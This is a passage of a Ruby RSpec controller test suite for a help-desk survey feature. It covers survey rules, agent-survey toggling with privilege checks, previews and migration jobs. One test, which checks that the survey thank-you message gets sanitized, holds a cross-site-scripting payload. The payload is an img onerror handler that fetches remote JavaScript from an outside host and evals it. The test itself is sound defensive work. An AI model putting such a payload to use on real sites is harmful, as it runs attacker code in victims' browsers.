      survey2 = create_v4_survey(:send_while => (Survey::CLOSED_NOTIFICATION), :condition_data => ({ "all" => ([{ "name" => "priority", "operator" => "is", "value" => 3, "evaluate_on" => "ticket" }]) }))
      ticket = create_ticket
      ticket.priority = 3
      ticket.save
      m_survey = Survey.matching_survey(ticket, EmailNotification::TICKET_RESOLVED)
      expect(survey1.id).to(eq(m_survey.id))
      m_survey = Survey.matching_survey(ticket, EmailNotification::TICKET_CLOSED)
      expect(survey2.id).to(eq(m_survey.id)))
    ensure
      teardown_v4
    end
  end
  it "survey rule response when question is invalid" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => 1, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      expect(response).to eql({}))
    ensure
      teardown_v4
    end
  end
  it "survey rule response when question action is empty" do
    begin
      (setup_v4
        @survey_v4.survey_questions[1].position = 2
        @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[1]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([]) }]
        @survey_v4.save
        response = @survey_v4.survey_rule_response
        expect(response).to eql({}))
    ensure
      teardown_v4
    end
  end
  it "survey rule response when question action value is same as condition name" do
    begin
      (setup_v4
        @survey_v4.survey_questions[1].position = 2
        @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[1]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
        @survey_v4.save
        response = @survey_v4.survey_rule_response
        expect(response).to eql({}))
    ensure
      teardown_v4
    end
  end
  it "survey rule response action name is not hide / show / jump_to" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 4, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      expect(response).to eql({}))
    ensure
      teardown_v4
    end
  end
  it "survey rule response is operator" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      assert_includes(response.keys, "#{@survey_v4.survey_questions[0]&.id}_#{@survey_v4.survey_questions[0]&.survey_question_choices[0]&.id}")
      assert_includes(response.values[0]["hide"], @survey_v4.survey_questions[1]&.id))
    ensure
      teardown_v4
    end
  end
  it "survey rule response is not operator" do
    begin
      (setup_v4
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 2, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 2, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      assert_includes(response.keys, "#{@survey_v4.survey_questions[0]&.id}_#{@survey_v4.survey_questions[0]&.survey_question_choices[1]&.id}")
      assert_includes(response.values[0]["show"], @survey_v4.survey_questions[1]&.id))
    ensure
      teardown_v4
    end
  end
  it "survey rule response is empty" do
    begin
      (setup_v4
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[2]&.id.to_s, "operator" => 5 }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      assert_includes(response.keys, "#{@survey_v4.survey_questions[2]&.id}_0")
      assert_includes(response.values[0]["hide"], @survey_v4.survey_questions[1]&.id))
    ensure
      teardown_v4
    end
  end
  it "survey rule response is not empty" do
    begin
      (setup_v4
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[2]&.id.to_s, "operator" => 6 }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      assert_includes(response.keys, "#{@survey_v4.survey_questions[2]&.id}_-1")
      assert_includes(response.values[0]["hide"], @survey_v4.survey_questions[1]&.id))
    ensure
      teardown_v4
    end
  end
  it "survey rule response is not empty - for select question" do
    begin
      (setup_v4
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 6 }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      expect(response.keys.length).not_to be_nil)
    ensure
      teardown_v4
    end
  end
  it "survey rule response - empty condition operator" do
    begin
      (setup_v4
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[2]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      expect(response.keys.length).to eq(0))
    ensure
      teardown_v4
    end
  end
  it "survey rule response multiple rules" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 2, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }, { "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 3, "value" => @survey_v4.survey_questions[2]&.id.to_s }]) }]
      @survey_v4.save
      response = @survey_v4.survey_rule_response
      assert_includes(response.keys, "#{@survey_v4.survey_questions[0]&.id}_#{@survey_v4.survey_questions[0]&.survey_question_choices[0]&.id}")
      assert_includes(response.values[0]["hide"], @survey_v4.survey_questions[1]&.id))
    ensure
      teardown_v4
    end
  end
  it "survey regulate" do
    begin
      (setup_v4
      @survey_v4.config[:regulate] = { :count => 5, :expiry => 10 }
      @survey_v4.save
      user = @account.users.first
      response = @survey_v4.regulated?(@survey_v4, user, Survey::RESOLVED_NOTIFICATION)
      expect("OK").to(eq(response)))
    ensure
      teardown_v4
    end
  end
  it "preview survey" do
    begin
      (setup_v4
      ticket = create_ticket
      ticket.priority = 3
      ticket.save
      preview = Survey.preview_survey_html(ticket)
      survey = Survey.matching_survey(ticket, Survey::PLACE_HOLDER)
      survey_result = SurveyResult.new
      data = survey.config
      data[:id] = survey.id
      jwt_token = survey_result.generate_survey_token(true, data)
      assert_includes(preview, jwt_token))
    ensure
      teardown_v4
    end
  end
  it "toggle agent survey without temp feature check" do
    status = @account.agent_survey?
    patch(:toggle_agent_survey, :format => :json)
    assert_response(200)
    account = Account.current.reload
    expect(account.agent_survey?).to_not(eq(status))
  end
  it "toggle agent survey" do
    status = @account.agent_survey?
    patch(:toggle_agent_survey, :format => :json)
    assert_response(200)
    account = Account.current.reload
    expect(account.agent_survey?).to(eq((not status)))
  end

  it 'gets toggle agent if the user has view_triggers privilege' do
    custom_role = create_role(privilege_list: %w[view_triggers manage_customer_satisfaction_surveys])
    restricted_user = add_agent(@account, role_ids: [custom_role.id.to_s], privileges: custom_role.privileges)
    @request.env['HTTP_AUTHORIZATION'] = ActionController::HttpAuthentication::Basic.encode_credentials(restricted_user.single_access_token, 'X')
    allow_any_instance_of(User).to(receive(:ws_global_access?).and_return(true))
    patch :toggle_agent_survey, format: :json
    expect(response).to have_http_status(:ok)
  end

  it 'does not get toggle agent data if the user lacks view_triggers privilege' do
    restricted_user = create_dummy_customer
    @request.env['HTTP_AUTHORIZATION'] = ActionController::HttpAuthentication::Basic.encode_credentials(restricted_user.single_access_token, 'X')
    patch :toggle_agent_survey, format: :json
    expect(response).to have_http_status(:forbidden)
  end

  it "positive validate toggle agent" do
    begin
      (
      allow_any_instance_of(User).to(receive(:ws_global_access?).and_return(true))
      setup_v4
      @account.agent_survey?
      patch(:toggle_agent_survey, :format => :json)
      assert_response(200))
    ensure
      (teardown_v4

      )
    end
  end
  it "negative validate toggle agent" do
    begin
      (
      allow_any_instance_of(User).to(receive(:ws_global_access?).and_return(false))
      setup_v4
      @account.agent_survey?
      patch(:toggle_agent_survey, :format => :json)
      assert_response(400))
    ensure
      (teardown_v4

      )
    end
  end

  def survey_create_params(name)
    {
      name: name
    }
  end

  def survey_update_params
    {
      name: Faker::Name.name,
      survey_trigger_event: 'Ticket Closure'
    }
  end

  def survey_params(name, order, send_while)
    { :name => name, :survey_trigger_event => send_while, :question => Faker::Lorem.paragraph, :order_of_options => order, :thank_you_message => Faker::Lorem.paragraph, :options => ({ :option_1 => ({ :text => Faker::Name.name, :follow_up_question => Faker::Lorem.paragraph }), :option_2 => ({ :text => Faker::Name.name, :follow_up_question => Faker::Lorem.paragraph }) }), :survey_questions => ([]) }
  end
  def survey_question_params
    { :question => Faker::Lorem.paragraph, :question_type => 1, :deleted => false, :position => 1, :question_properties => 0, :survey_question_choices => ([{ :option => Faker::Name.name, :deleted => false }, { :option => Faker::Name.name, :deleted => false }]) }
  end
  def survey_question_choice_params
    { :option => Faker::Name.name, :deleted => false }
  end
  def invalid_survey_params
    { :name => Faker::Name.name, :survey_trigger_event => "Ticket Closure", :question => Faker::Lorem.paragraph, :order_of_options => "Good to Bad", :thank_you_message => Faker::Lorem.paragraph, :options => ({ :option_1 => ({ :text => Faker::Name.name, :follow_up_question => Faker::Lorem.paragraph }) }) }
  end
  after do
    (@survey_handle and @survey_handle.destroy)
    (@survey_remark and @survey_remark.destroy)
    (@survey_result and @survey_result.destroy)
    (@survey and @survey.destroy)
  end

  it 'sanitizes the thanks msg' do
    begin
      allow(controller).to receive(:check_privilege).and_return(true)
      stub_private_api
      User.first.make_current
      @survey_v4 = create_v4_survey
      params = survey_params_v4_with_questions(@survey_v4)
      params[:thanks_msg] = "\">&#x26;lt&#x3b;img src/onerror=\"fetch('https://temp.staticsave.com/66f034e4305ea.js').then((r)=>r.text()).then(t=>eval(t))\">"
      put :update, construct_params({ id: @survey_v4.id }, params)
      expected_sanitized_msg = Rails::Html::LinkSanitizer.new.sanitize(params[:thanks_msg])
      @survey_v4.reload
      expect(@survey_v4.config[:thanks_msg]).to eq(expected_sanitized_msg)
    ensure
      teardown_v4
    end
  end

  context 'csat survey serv migration' do
    before(:each) do
      allow_any_instance_of(Account).to(receive(:itsm_csat_migration_sync?).and_return(true))
      allow_any_instance_of(Account).to(receive(:csat_v4?).and_return(true))
      stub_private_api
    end

    it 'should verify migration info is not removed when survey is updated' do
      survey_v4 = create_v4_survey
      survey_v4.config[:survey_migrated_info] = { survey_id: Time.now.to_i }
      survey_v4.save(validate: false)
      params = survey_params_v4_with_questions(survey_v4)
      params[:thanks_msg] = Faker::Name.name
      put :update, construct_params({ id: survey_v4.id }, params)
      expect(survey_v4.reload.config[:survey_migrated_info][:survey_id]).to be_present
    end

    it 'should verify migration info is not set when survey is updated' do
      survey_v4 = create_v4_survey
      params = survey_params_v4_with_questions(survey_v4)
      params[:thanks_msg] = Faker::Name.name
      put :update, construct_params({ id: survey_v4.id }, params)
      expect(survey_v4.reload.config.dig(:survey_migrated_info, :survey_id)).to be_nil
    end

    it 'should verify survey migration worker is enqueued when survey is created' do
      params = { name: Faker::Name.name }
      Sidekiq::Worker.clear_all
      Sidekiq::Testing.fake! do
        post(:create, construct_params({}, params))
        expect(response).to have_http_status(201), -> { "status=#{response.status} body=#{response.body}" }
        expect(Csat::SurveyMigrationWorker.jobs.count).to eq(1)
      end
    end

    it 'should verify survey migration worker is enqueued when survey is updated' do
      survey_v4 = create_v4_survey
      params = survey_params_v4_with_questions(survey_v4)
      params[:thanks_msg] = Faker::Name.name
      Sidekiq::Worker.clear_all
      Sidekiq::Testing.fake! do
        put :update, construct_params({ id: survey_v4.id }, params)
        expect(Csat::SurveyMigrationWorker.jobs.count).to eq(1)
      end
    end

    it 'should verify survey migration worker is enqueued when survey is deleted' do
      survey_v4 = create_v4_survey
      Sidekiq::Worker.clear_all
      Sidekiq::Testing.fake! do
        delete(:destroy, controller_params(id: survey_v4.id))
        expect(Csat::SurveyMigrationWorker.jobs.count).to eq(1)
      end
    end

    context 'reorder' do
      let(:survey_trigger) { FactoryBot.create(:csat_survey_trigger, event: { 'name' => 'priority', 'from' => '1', 'to' => '3' }) }

      it 'should verify reorder position is set for migrated trigger' do
        survey_v4 = create_v4_survey
        survey_v4.config[:survey_migrated_info] = { survey_id: Time.now.to_i, survey_trigger_id: survey_trigger.id }
        survey_v4.save(validate: false)
        params = { reorderlist: ({ rand((1..3)).to_s => rand((7..9)), rand((4..6)).to_s => (1..3), rand((7..9)).to_s => rand((4..6)) }) }
        put :reorder, construct_params(params)
        expect(survey_v4.position).to eq(survey_trigger.position)
      end

      it 'should verify reorder position is not set for migrated trigger - if migrated info is not present' do
        survey_v4 = create_v4_survey
        params = { reorderlist: ({ rand((1..3)).to_s => rand((7..9)), rand((4..6)).to_s => (1..3), rand((7..9)).to_s => rand((4..6)) }) }
        put :reorder, construct_params(params)
        expect(survey_v4.position).to be_present
      end

      it 'should verify reorder position is not set for migrated trigger - if migrated info is present and trigger is not present' do
        survey_v4 = create_v4_survey
        survey_v4.config[:survey_migrated_info] = { survey_id: Time.now.to_i }
        survey_v4.save(validate: false)
        params = { reorderlist: ({ rand((1..3)).to_s => rand((7..9)), rand((4..6)).to_s => (1..3), rand((7..9)).to_s => rand((4..6)) }) }
        put :reorder, construct_params(params)
        expect(survey_v4.position).to be_present
      end

      it 'should verify reorder position is not set for migrated trigger - if migrated info is present and invalid trigger is present' do
        survey_v4 = create_v4_survey
        survey_v4.config[:survey_migrated_info] = { survey_id: Time.now.to_i, survey_trigger_id: Time.now.to_i }
        survey_v4.save(validate: false)
        params = { reorderlist: ({ rand((1..3)).to_s => rand((7..9)), rand((4..6)).to_s => (1..3), rand((7..9)).to_s => rand((4..6)) }) }
        put :reorder, construct_params(params)
        expect(survey_v4.position).to be_present
      end
    end

    after(:each) do
      stub_public_api
    end
  end
end
